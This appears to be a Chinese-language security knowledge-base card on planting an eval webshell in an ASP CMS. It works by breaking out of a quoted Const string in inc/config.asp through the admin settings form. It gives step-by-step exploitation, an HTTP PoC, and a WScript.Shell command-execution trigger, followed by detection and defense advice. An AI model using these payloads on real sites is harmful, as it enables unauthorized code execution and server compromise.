---
id: web-dotnet-iis-asp-config-const-quote-breakout-webshell
title: ASP 后台网站设置写入 inc/config.asp：闭合 Const 字符串注入 eval 实现配置插马
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-config-const-quote-breakout-webshell
aliases:
- config.asp 插马
- ASP 配置写马
- Const 字符串闭合注入
- 网站设置 getshell
- lssy CMS 代码执行
tags:
- asp
- iis
- config-write
- webshell
- code-injection
- backoffice
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V833
  verified_at: '2026-11-15T22:45:13+08:00'
  notes: 已对照原文与 5 图核对：admin_setup.asp 用 FSO 重建 ../inc/config.asp 且各字段 Const 行仅加双引号未转义，闭合 payload x":eval request("cmd")' 按写入逻辑可生成合法 VBScript（README 中已注明原文无最终 payload/执行截图，confidence medium）；已将『被 xyconn.asp 以 include 引用』改为原文可支撑的推断表述（inc 为配置/通用函数目录，具体 include 行未展示）。dedup 最高候选为 web.config/其他 config 写马与上传链，非同链；dup-scan 无 pair；upload.asp right(filename,3) 白名单+黑名单未绕过，按半链排除成立；SQLi/CSRF/KindEditor HTML 上传按通用卡覆盖合理；源码版本 Lssy-v4.4 非受影响区间，不设 affected_versions；未实测。
---

## 一句话结论

ASP 后台「网站基本设置」用 `FileSystemObject.CreateTextFile` 把各表单字段原样写进 `inc/config.asp` 的 `Const 名称="<用户输入>"'注释` 行，输入值未做引号转义；攻击者提交 `x":eval request("cmd")'` 这类值闭合字符串常量，并在 `:` 后追加 VBScript 语句、用 `'` 注释掉行尾，config.asp 被前台页面 include 时即执行注入的 ASP 代码，形成配置插马。

## 原理

- 保存设置的代码用 FSO 重建配置文件（原文的 `admin_setup.asp`）：
  `set fso=Server.CreateObject("Scripting.FileSystemObject")`、`set hf=fso.CreateTextFile(Server.mappath("../inc/config.asp"),true)`，随后对每个字段执行
  `hf.write "Const wzname=" & chr(34) & trim(request.form("wzname")) & chr(34) & "'网站名称" & vbcrlf`。
- 写入内容是 `Const 字段="` + 原始输入 + `"'注释`，输入中的双引号、冒号、单引号都没有被转义或过滤；`trim` 只去首尾空白。
- 提交 `wzname=x":eval request("cmd")'` 时，生成行为
  `Const wzname="x":eval request("cmd")'"'网站名称`：
  第一个双引号结束字符串常量，`:` 分隔下一条语句 `eval request("cmd")`，其后的 `'` 把剩余部分（包括代码自己追加的引号和注释文字）全部注释掉，VBScript 语法保持合法。
- `config.asp` 本身被写成以 `<%` 开头、`%>` 结尾的 ASP 文件；按该 CMS 的 `inc` 配置文件用法（原文未给出具体 include 行，仅说明 inc 为「配置及一些通用功能函数」目录），它会被前台/后台页面引用，一旦写入成功，引用它的页面就会在服务端执行注入的 `eval`，攻击者用 `cmd` 参数传入任意 VBScript 表达式（如 `Response.Write(CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll)`）即可回显命令。
- 为什么成立：后台设置功能把用户输入当数据写入，但目标文件是会被服务端执行的 ASP 源码；字符串常量边界被用户输入打破后，数据就变成了代码。同类问题也适用于其它把表单直接拼进 `.asp/.aspx/.php` 配置文件的设置页。

## 触发条件

- 攻击者已进入后台设置页（弱口令/越权/CSRF 添加管理员等），或能借 CSRF 让管理员提交设置表单。
- `inc/config.asp`（或等价配置路径）对 IIS 工作进程可写，且被其它页面 include。
- 保存逻辑把表单值直接拼进字符串常量，未转义引号/冒号/换行。
- IIS 解析 `.asp`，且配置目录未被禁止执行（若仅作为静态文件读取则不会执行注入代码）。

## 利用步骤

1. 登录后台，打开「网站基本设置」页，确认保存接口（如 `admin_setup.asp?act=ok`）与字段名（wzname、descriptions、keywords、wzurl 等多个字段均可作为注入点）。
2. 在任意字段提交闭合串，例如 `wzname=x":eval request("cmd")'`；保存后服务器重建 `inc/config.asp`。
3. 访问引用 config.asp 的任意前台页面（如 `index.asp`），带上 `?cmd=<VBScript 表达式>` 触发行内 `eval`。
4. 验证命令执行：`cmd=Response.Write(CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll)`；成功后可用同一 eval 写独立 webshell 或进一步操作。
5. 若被 `trim`/过滤影响，改用不含首尾空格的表达式；若引号被替换，尝试其它字段或利用未转义的单引号/冒号组合。
6. 恢复现场：删除或还原 config.asp，避免站点持续带马。

## PoC

```http
POST /admin/admin_setup.asp?act=ok HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

wzname=x%22%3Aeval%20request(%22cmd%22)%27&descriptions=a&keywords=a
```

生成的 `inc/config.asp` 关键行：

```asp
<%
Const wzname="x":eval request("cmd")'"'网站名称
...
%>
```

触发：

```text
GET /index.asp?cmd=Response.Write(CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll)
```

说明：原文只给出写入源码并标注「代码执行/配置插马」，未给出最终 payload 与执行截图；以上 payload 按该写入逻辑构造，需按目标字段过滤与 VBScript 语法实测（confidence: medium）。

## 变体与关联

- 变体：正向/反向利用后台 CSRF——原文同一套源码的管理员添加接口无 CSRF 防护，可先 CSRF 添加管理员再进入后台写配置。
- 变体：其它后台「基本设置/站点配置」同样把输入写入 `.asp` 配置文件时，闭合字符串的手法通用；PHP 侧同类见 `web-php-taocms-config-write-safeword-quote-escape-getshell`、`web-php-rce-zhicms-manage-set-siteconfig-write`。
- 关联：`web-dotnet-iis-asp-webshell-execute-obfuscation`（ASP 一句话/加密马）；`web-dotnet-iis-webconfig-handler-self-execution`（写 web.config 让 IIS 执行代码的另一条配置面）。
- 边界：配置目录不可写、配置被改成只读/数据库存储、写入前做引号转义或白名单，均会使链失效；后台鉴权强度决定前置门槛。

## 检测与防御

- 检测：监控 `inc/config.asp` 等配置文件的 mtime/内容变化与写入进程；配置文件出现 `eval`、`Execute`、`ExecuteGlobal`、`CreateObject("WScript.Shell")` 等异常语句；后台设置接口的 POST 值含 `"`、`:`、`'` 组合。
- 防御：保存设置时对写入配置的值做严格白名单（引号/冒号/换行转义）、用模板/序列化格式而非拼接源码；配置文件设为 Web 进程只读，或改存数据库；后台设置接口加 CSRF Token 与二次确认；IIS 禁止配置目录脚本执行。
